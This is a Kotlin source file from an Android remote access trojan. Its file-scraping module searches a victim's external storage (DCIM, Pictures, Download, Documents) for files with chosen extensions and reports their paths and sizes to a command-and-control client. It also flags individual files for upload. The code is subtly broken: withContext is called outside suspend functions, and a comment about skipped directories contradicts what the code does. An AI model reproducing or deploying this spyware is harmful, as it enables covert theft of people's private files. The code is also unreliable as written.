package com.cyberneurova.rat.utils

import android.content.Context
import android.os.Environment
import com.cyberneurova.rat.core.C2Client
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

object FileScrapingEngine {

    /**
     * Recursively scans a directory for files matching specific extensions.
     * @param context Android Context
     * @param c2Client C2 Client instance to send results
     * @param extensions List of file extensions to search for (e.g., listOf("jpg", "pdf"))
     * @param maxDepth Maximum recursion depth to prevent stack overflow
     */
    fun scanForFiles(context: Context, c2Client: C2Client, extensions: List<String>, maxDepth: Int = 3) {
        withContext(Dispatchers.IO) {
            try {
                // Start scanning from External Storage (Public)
                val startDir = Environment.getExternalStorageDirectory()
                val foundFiles = mutableListOf<File>()
                
                scanDirectory(startDir, extensions, maxDepth, 0, foundFiles)

                // Send summary to C2
                val fileList = JSONArray()
                foundFiles.forEach { file ->
                    fileList.put(JSONObject().apply {
                        put("path", file.absolutePath)
                        put("size_kb", file.length() / 1024)
                        put("name", file.name)
                    })
                }

                val payload = JSONObject().apply {
                    put("type", "file_scan_result")
                    put("extensions_searched", JSONArray(extensions))
                    put("count", foundFiles.size)
                    put("files", fileList)
                }
                c2Client.sendData(payload)

            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", "FileScan: ${e.message}"))
            }
        }
    }

    private fun scanDirectory(dir: File, extensions: List<String>, maxDepth: Int, currentDepth: Int, results: MutableList<File>) {
        if (currentDepth > maxDepth) return
        if (!dir.exists() || !dir.isDirectory) return

        try {
            val files = dir.listFiles() ?: return
            
            for (file in files) {
                // Skip hidden files/folders
                if (file.name.startsWith(".")) continue

                if (file.isFile) {
                    val extension = file.extension.lowercase()
                    if (extensions.contains(extension)) {
                        // Limit file size to avoid sending huge files blindly (e.g., < 10MB)
                        if (file.length() < 10 * 1024 * 1024) {
                            results.add(file)
                        }
                    }
                } else if (file.isDirectory) {
                    // Skip common non-target directories to save time
                    if (file.name in listOf("Android", "DCIM", "Pictures", "Download", "Documents")) {
                         scanDirectory(file, extensions, maxDepth, currentDepth + 1, results)
                    }
                }
            }
        } catch (e: Exception) {
            // Permission denied or IO error, skip this directory
        }
    }

    /**
     * Prepares a specific file for upload.
     * In a full implementation, this would chunk the file and send it via binary stream.
     */
    fun prepareFileForUpload(context: Context, filePath: String, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val file = File(filePath)
                if (file.exists()) {
                     val payload = JSONObject().apply {
                         put("type", "file_upload_ready")
                         put("path", file.absolutePath)
                         put("size", file.length())
                         // In real scenario, we'd start sending chunks here
                     }
                     c2Client.sendData(payload)
                }
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", "UploadPrep: ${e.message}"))
            }
        }
    }
}
